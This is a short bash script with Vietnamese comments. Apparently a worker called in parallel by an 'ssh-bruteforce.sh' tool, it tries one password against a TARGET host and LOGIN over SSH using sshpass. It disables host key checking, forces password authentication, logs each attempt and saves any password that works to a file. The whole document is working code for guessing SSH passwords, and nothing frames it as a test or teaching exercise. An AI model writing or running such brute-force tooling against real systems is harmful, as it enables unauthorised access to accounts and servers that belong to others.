#!/usr/bin/env bash
# Thử 1 mật khẩu qua SSH (được ssh-bruteforce.sh gọi song song). Tham số: <số thứ tự> <mật khẩu>
n=$1; pw=$2
[ -e "$FOUND" ] && exit 0
sshpass -p "$pw" ssh -n -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR \
    -o PubkeyAuthentication=no -o PreferredAuthentications=password -o NumberOfPasswordPrompts=1 \
    -o ConnectTimeout=4 -o ServerAliveInterval=2 -o ServerAliveCountMax=2 "${LOGIN}@${TARGET}" true 2>/tmp/bf-err.$$
rc=$?
err=$(cat /tmp/bf-err.$$); rm -f /tmp/bf-err.$$
if [ $rc -eq 0 ]; then
  echo "$pw" > "$FOUND"; echo "[+] $(date +%T) #$n '$pw' -> ĐĂNG NHẬP THÀNH CÔNG"
elif [ $rc -eq 5 ] || echo "$err" | grep -q 'Permission denied'; then
  echo "[-] $(date +%T) #$n '$pw' -> sai"
else
  echo "[x] $(date +%T) #$n '$pw' -> không kết nối được (timeout, bị chặn?)"
fi
exit 0
